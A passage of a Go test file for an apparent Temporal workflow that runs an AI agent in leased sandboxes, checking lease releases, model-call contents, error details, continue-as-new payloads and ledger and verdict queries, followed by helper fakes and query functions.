				t.Errorf("requests named toolsets %q, want %q", toolsets, tt.wantToolsets)
			}
			if tt.wantBrief != "" && string(signals.brief) != tt.wantBrief {
				t.Errorf("the brief records %s, want %s", signals.brief, tt.wantBrief)
			}
			if tt.wantSideEffects != nil && signals.sideEffects != *tt.wantSideEffects {
				t.Errorf("recorded %d SideEffects, want %d", signals.sideEffects, *tt.wantSideEffects)
			}
			if want := len(slices.CompactFunc(slices.Clone(tt.wantToolsets), slices.Equal)); tt.wantToolsets != nil && !tt.beforeToolsets && signals.toolsetsMarkers != want {
				t.Errorf("recorded toolsets %d times, want %d", signals.toolsetsMarkers, want)
			}
			// Each sandbox asked for a lease is released once, unless kept.
			wantReleases := len(leased)
			if tt.wantKept {
				wantReleases--
			}
			wantReleases += tt.extraReleases - tt.wantLost
			if releases != wantReleases {
				t.Errorf("released %d times, want %d", releases, wantReleases)
			}
			if tt.wantTimed != nil && !slices.Equal(wakes.timed, tt.wantTimed) {
				t.Errorf("wakes timed %v, want %v", wakes.timed, tt.wantTimed)
			}
			if tt.wantWarned != nil && !slices.ContainsFunc(wakes.warned, func(w string) bool {
				return !slices.ContainsFunc(tt.wantWarned, func(want string) bool { return !strings.Contains(w, want) })
			}) {
				t.Errorf("warned %q, want a line holding %q", wakes.warned, tt.wantWarned)
			}
			if tt.wantWakes != nil && !slices.Equal(wakes.outcomes, tt.wantWakes) {
				t.Errorf("wakes %q, want %q", wakes.outcomes, tt.wantWakes)
			}
			if tt.wantSteps != nil && !slices.Equal(steps, tt.wantSteps) {
				t.Errorf("steps %q, want %q", steps, tt.wantSteps)
			}
			// A resumed run calls the provider it recorded, empty before the field.
			provider := definition().Agent.Provider
			if tt.resume != nil {
				provider = tt.resume.GetAgent().GetProvider()
			}
			for i, in := range heard {
				if in.GetProvider() != provider {
					t.Errorf("model call %d names provider %q, want %q", i, in.GetProvider(), provider)
				}
			}
			if tt.notSaid != "" {
				for i, in := range heard {
					if strings.Contains(said(in.GetContext()), tt.notSaid) {
						t.Errorf("model call %d reads %q, want none to hold %q", i, said(in.GetContext()), tt.notSaid)
					}
				}
			}
			for i, in := range heard {
				whole, err := protojson.Marshal(in)
				if err != nil {
					t.Fatal(err)
				}
				for _, mark := range tt.unheard {
					if strings.Contains(string(whole), mark) {
						t.Errorf("model call %d holds %q", i, mark)
					}
				}
			}
			if got := int(admitted.Load()); got != tt.wantAdmits {
				t.Errorf("admitted %d times, want %d", got, tt.wantAdmits)
			}
			if tt.wantOffered != nil {
				var offered []string
				for _, tool := range heard[0].GetTools().GetTools() {
					offered = append(offered, tool.GetName())
				}
				if !slices.Equal(offered, tt.wantOffered) {
					t.Errorf("the first model call offers %q, want %q", offered, tt.wantOffered)
				}
			}
			if tt.wantToolsRead != nil && !slices.Equal(toolsRead, tt.wantToolsRead) {
				t.Errorf("the provider's Tools read %v, want %v", toolsRead, tt.wantToolsRead)
			}
			if tt.wantGrant != nil {
				if got := queryGrant(t, env); !proto.Equal(got, tt.wantGrant) {
					t.Errorf("GetGrant %v, want %v", got, tt.wantGrant)
				}
			}
			for i, want := range tt.wantSaid {
				if i >= len(heard) {
					t.Errorf("model call %d never made", i)
					continue
				}
				for _, w := range want {
					if !strings.Contains(said(heard[i].GetContext()), w) {
						t.Errorf("model call %d reads %q, want it to hold %q", i, said(heard[i].GetContext()), w)
					}
				}
			}

			if tt.wantFeedback != "" {
				if len(heard) < 2 {
					t.Fatal("model call 1 never made")
				}
				messages := heard[1].GetContext().GetMessages()
				if got := messages[len(messages)-1].GetContent(); got != tt.wantFeedback {
					t.Errorf("model call 1 reads %d bytes ending %q, want %d ending %q", len(got), got[max(0, len(got)-60):], len(tt.wantFeedback), tt.wantFeedback[len(tt.wantFeedback)-60:])
				}
			}

			if tt.wantInput != nil {
				var got []string
				for _, m := range heard[len(heard)-1].GetContext().GetMessages() {
					if m.GetRole() == "user" {
						got = append(got, m.GetContent())
					}
				}
				if !slices.Equal(got, tt.wantInput) {
					t.Errorf("the Agent reads %q, want %q", got, tt.wantInput)
				}
			}

			switch {
			case tt.wantErrType != "":
				var app *temporal.ApplicationError
				if !errors.As(err, &app) || app.Type() != tt.wantErrType {
					t.Fatalf("want error type %q, got %v", tt.wantErrType, err)
				}
				// What the Operant's caller decodes, after the error crosses the wire.
				converter := temporal.GetDefaultFailureConverter()
				if !errors.As(converter.FailureToError(converter.ErrorToFailure(app)), &app) {
					t.Fatalf("got no ApplicationError back from %v", app)
				}
				var denied LeaseDenied
				if app.HasDetails() {
					if err := app.Details(&denied); err != nil {
						t.Fatal(err)
					}
				}
				if denied != tt.wantDenied {
					t.Errorf("got details %+v, want %+v", denied, tt.wantDenied)
				}
				if tt.wantErrText != "" && app.Message() != tt.wantErrText {
					t.Errorf("got message %q, want %q", app.Message(), tt.wantErrText)
				}
				if cause := errors.Unwrap(app); tt.wantErrCause != "" && (cause == nil || !strings.Contains(cause.Error(), tt.wantErrCause)) {
					t.Errorf("got cause %v, want one holding %q", cause, tt.wantErrCause)
				}
				for _, mark := range grantMarks {
					if strings.Contains(app.Message(), mark) {
						t.Errorf("got message %q, which holds %q", app.Message(), mark)
					}
				}
				if got := queryVerdicts(t, env); len(got) != 0 {
					t.Errorf("verdicts %v, want none", got)
				}
				return
			case tt.wantCancel:
				if !temporal.IsCanceledError(err) {
					t.Fatalf("want cancelled, got %v", err)
				}
			case tt.wantComplete:
				var value *operantv1.Result
				if err != nil || env.GetWorkflowResult(&value) != nil || !proto.Equal(value, tt.wantResult) {
					t.Fatalf("want completed with %v, got %v and %v", tt.wantResult, value, err)
				}
			default:
				var can *workflow.ContinueAsNewError
				if !errors.As(err, &can) {
					t.Fatalf("want continue-as-new, got %v", err)
				}
				var next converter.RawValue
				var resume *operantv1.Resume
				if err := codec.Converter().FromPayloads(can.Input, &next, &resume); err != nil {
					t.Fatal(err)
				}
				if !proto.Equal(next.Payload(), raw.Payload()) {
					t.Errorf("the next run's Charter is %v", next.Payload())
				}
				marked := string(can.Input.GetPayloads()[0].GetMetadata()[converter.MetadataEncoding]) == codec.Encoding
				if large := proto.Size(raw.Payload()) >= codec.Threshold; marked != large {
					t.Errorf("the next run's Charter is compressed = %v, want %v", marked, large)
				}
				if tt.wantResume != nil {
					tt.wantResume(t, resume)
				}
				// The queries answer what the next run resumes with.
				if got := queryVerdicts(t, env); !slices.EqualFunc(got, resume.GetAgent().GetVerdicts(), func(a, b *agentv1.Verdict) bool { return proto.Equal(a, b) }) {
					t.Errorf("GetVerdicts %v, want %v", got, resume.GetAgent().GetVerdicts())
				}
				kept := &operantv1.Ledger{}
				if held := resume.GetAgent().GetSession()[LedgerKey]; held != nil {
					if err := held.UnmarshalTo(kept); err != nil {
						t.Fatal(err)
					}
				}
				if got := queryLedger(t, env); !proto.Equal(got, kept) {
					t.Errorf("GetLedger %v, want the %v the next run resumes with", got, kept)
				}
			}

			value, err := env.QueryWorkflow(GetResultQueryName)
			if err != nil {
				t.Fatal(err)
			}
			var got *operantv1.Result
			if err := value.Get(&got); err != nil {
				t.Fatal(err)
			}
			if !proto.Equal(got, tt.wantResult) {
				t.Errorf("result %v, want %v", got, tt.wantResult)
			}
			if tt.wantLedger != nil || tt.wantModelCalls != nil || tt.beforeModelCalls {
				got := queryLedger(t, env)
				calls := got.ModelCalls
				got.ModelCalls = nil
				if tt.wantLedger != nil && !proto.Equal(got, tt.wantLedger) {
					t.Errorf("GetLedger %v, want %v", got, tt.wantLedger)
				}
				if tt.wantModelCalls != nil || tt.beforeModelCalls {
					if len(calls) != len(tt.wantModelCalls) {
						t.Fatalf("GetLedger model calls %v, want %v", calls, tt.wantModelCalls)
					}
					for i, want := range tt.wantModelCalls {
						if !proto.Equal(calls[i], want) {
							t.Errorf("GetLedger model call %d %v, want %v", i+1, calls[i], want)
						}
					}
				}
			}
		})
	}
}

// stepsPrepare sets a Prepare that adds its sandbox to steps.
func stepsPrepare(op *testOperant) {
	op.Prepare = func(_ workflow.Context, _ *agentv1.Task, sandbox *sandboxv1.Handle) error {
		steps = append(steps, "prepare "+sandbox.GetSandboxId())
		return nil
	}
}

// stepsOf sets Prepare to note the scopes grant.Of reads, and the Charter's scope.
func stepsOf(op *testOperant) {
	op.Prepare = func(ctx workflow.Context, charter *agentv1.Task, _ *sandboxv1.Handle) error {
		steps = append(steps, "prepare reads "+scopes(grant.Of(ctx))+" over "+charter.GetScope())
		return nil
	}
}

// admitPapers is the step fake's Admit adds for papers.
const admitPapers = "admit " + papersScope

// stagedOn is the step fake's Stage adds for the asset at p, read under scope.
func stagedOn(sandbox, p, scope string) string {
	return "stage " + p + " on " + sandbox + " reading " + scope
}

// queryGrant reads GetGrant from the workflow under test.
func queryGrant(t *testing.T, env *testsuite.TestWorkflowEnvironment) *operantv1.Grant {
	t.Helper()
	value, err := env.QueryWorkflow(GetGrantQueryName)
	if err != nil {
		t.Fatal(err)
	}
	var got *operantv1.Grant
	if err := value.Get(&got); err != nil {
		t.Fatal(err)
	}
	return got
}

// queryLedger reads GetLedger from the workflow under test.
func queryLedger(t *testing.T, env *testsuite.TestWorkflowEnvironment) *operantv1.Ledger {
	t.Helper()
	value, err := env.QueryWorkflow(GetLedgerQueryName)
	if err != nil {
		t.Fatal(err)
	}
	var got *operantv1.Ledger
	if err := value.Get(&got); err != nil {
		t.Fatal(err)
	}
	return got
}

// refusedDecode is what Command's run answers input that it does not decode.
func refusedDecode(t *testing.T, input string) string {
	t.Helper()
	for _, tool := range agent.Command.Tools {
		if tool.Name == "run" {
			if _, err := tool.Decode(input); err != nil {
				return err.Error()
			}
		}
	}
	t.Fatalf("run decodes %s", input)
	return ""
}

func must[T any](v T, err error) T {
	if err != nil {
		panic(err)
	}
	return v
}

// guardedRun is a definition whose one rule refuses every run.
func guardedRun() agent.Def {
	return agent.Def{Tools: []agent.Toolset{agent.Command}, Policy: []agent.Rule{
		agent.Guard("run", func(agent.Scope, *sandboxv1.RunArgs) error { return agent.Refuse("no run") }),
	}}
}

// queryVerdicts reads GetVerdicts from the workflow under test.
func queryVerdicts(t *testing.T, env *testsuite.TestWorkflowEnvironment) []*agentv1.Verdict {
	t.Helper()
	value, err := env.QueryWorkflow(GetVerdictsQueryName)
	if err != nil {
		t.Fatal(err)
	}
	var got *agentv1.Verdicts
	if err := value.Get(&got); err != nil {
		t.Fatal(err)
	}
	return got.GetVerdicts()
}

// wantVerdicts holds a Resume's Agent to want's verdicts, in order.
func wantVerdicts(t *testing.T, r *operantv1.Resume, want ...*agentv1.Verdict) {
	t.Helper()
	if got := r.GetAgent().GetVerdicts(); !slices.EqualFunc(got, want, func(a, b *agentv1.Verdict) bool { return proto.Equal(a, b) }) {
		t.Errorf("verdicts %v, want %v", got, want)
	}
}

// offers adds a toolset of one tool, count.
func offers(count func(workflow.Context, *agent.Session, *emptypb.Empty) (*agentv1.ToolOutput, error)) func(*testOperant) {
	return func(op *testOperant) {
		op.Agent.Tools = append(op.Agent.Tools, agent.Toolset{Name: "count", Tools: []agent.Tool{agent.New("count", "Counts.", `{"type":"object"}`, count)}})
	}
}

func session(cwd *agentv1.WorkingDirectory, cursors *agentv1.Cursors) map[string]*anypb.Any {
	return map[string]*anypb.Any{agent.CwdKey: wrapped(cwd), "command": wrapped(cursors)}
}

// ranCdThenPwd is the ledger of a run that ran "cd src", then "pwd", which printed /workspace.
var ranCdThenPwd = &operantv1.Ledger{Entries: []*operantv1.LedgerEntry{
	{CallId: "c1", Tool: "run", Args: wrapped(&sandboxv1.RunArgs{Command: "cd src"})},
	{CallId: "c2", Tool: "run", Args: wrapped(&sandboxv1.RunArgs{Command: "pwd"}), OutputBytes: 10},
}}

// message is the entry a Message from alice leaves.
func message(text string) *operantv1.Entry {
	return &operantv1.Entry{Kind: operantv1.Kind_KIND_MESSAGE, From: "alice", Text: text}
}

func sameEntry(a, b *operantv1.Entry) bool { return proto.Equal(a, b) }

// sameAny compares what the Anys hold: the bytes of a message with a map field come in any order.
func sameAny(a, b *anypb.Any) bool {
	x, err1 := a.UnmarshalNew()
	y, err2 := b.UnmarshalNew()
	return err1 == nil && err2 == nil && proto.Equal(x, y)
}

func preparesFor(d time.Duration) func(*testOperant) {
	return func(op *testOperant) {
		op.Prepare = func(ctx workflow.Context, _ *agentv1.Task, _ *sandboxv1.Handle) error {
			return workflow.Sleep(ctx, d)
		}
	}
}

// slept is what the Agent reads of a relet that failed with failure.
func slept(failure string) string {
	return "No new sandbox was ready for the input above, so it waited for your next Message: " + failure
}

func equals[T proto.Message](want T) any {
	return mock.MatchedBy(func(got T) bool { return proto.Equal(got, want) })
}

// wakeLog records the outcome of each wake the workflow logs, and each Warn line.
type wakeLog struct {
	mu       sync.Mutex
	outcomes []string
	// timed is whether each wake's line carries sinceRelease.
	timed  []bool
	warned []string
}

func (l *wakeLog) Debug(string, ...any) {}
func (l *wakeLog) Warn(msg string, kv ...any) {
	l.mu.Lock()
	defer l.mu.Unlock()
	l.warned = append(l.warned, strings.TrimSpace(fmt.Sprintln(append([]any{msg}, kv...)...)))
}
func (l *wakeLog) Error(string, ...any) {}
func (l *wakeLog) Info(msg string, kv ...any) {
	if msg != "the Operant woke" {
		return
	}
	l.mu.Lock()
	defer l.mu.Unlock()
	timed := false
	for i := 0; i+1 < len(kv); i += 2 {
		switch kv[i] {
		case "outcome":
			l.outcomes = append(l.outcomes, kv[i+1].(string))
		case "sinceRelease":
			timed = true
		}
	}
	l.timed = append(l.timed, timed)
}
